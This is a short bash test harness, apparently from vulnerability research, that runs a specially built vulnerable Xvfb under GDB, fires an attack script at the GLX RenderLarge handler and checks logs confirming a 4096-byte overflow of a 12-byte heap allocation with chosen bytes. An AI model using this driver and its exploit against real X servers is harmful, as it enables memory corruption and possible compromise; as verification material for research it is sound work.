#!/bin/bash
# Live-process chosen-byte readback: plain pinned Xvfb under GDB, breakpoint
# immediately after the glibc memcpy in __glXDisp_RenderLarge (line 2207).
set -u
cd "$(dirname "$0")" || exit 2
E=../evidence
X=$(pwd)/../build-vuln-plain/hw/vfb/Xvfb
[ -x "$X" ] || { echo "plain Xvfb missing; build build-vuln-plain first"; exit 2; }
gdb -q -batch -x gdb-live-chosen.cmd --args "$X" :105 -listen tcp -port 6105 \
    -ac -screen 0 640x480x24 -nolisten unix > "$E/gdb-live-chosen.log" 2>&1 &
G=$!
sleep 4
python3 realwire.py 127.0.0.1 6105 attack > "$E/gdb-live-client.log" 2>&1
sleep 2
kill $G 2>/dev/null || true
wait $G 2>/dev/null || true
P=0; F=0
check() {
  local name="$1" file="$2"; shift 2; local ok=1 s
  for s in "$@"; do grep -Fq -- "$s" "$file" || { echo "FAIL $name: [$s]"; ok=0; }; done
  if [ "$ok" -eq 1 ]; then echo "PASS $name"; P=$((P+1)); else F=$((F+1)); fi
}
check 'GDB stopped after live memcpy with 4096 bytes into pinned buffer' \
  "$E/gdb-live-chosen.log" 'LIVE_MEMCPY_DST=' 'BYTES=4096' 'glxcmds.c, line 2207'
check 'Chosen 0x44 bytes visible past the 12-byte allocation in live server' \
  "$E/gdb-live-chosen.log" '0x44	0x44	0x44	0x44' 'OFFSET_4095=44'
check 'Client completed against live plain server' \
  "$E/gdb-live-client.log" 'SENT RenderLarge dataBytes=4096' 'SERVER_ALIVE=YES'
echo "RUN_GDB_OK $P PASS / $F FAIL"
[ "$F" -eq 0 ]
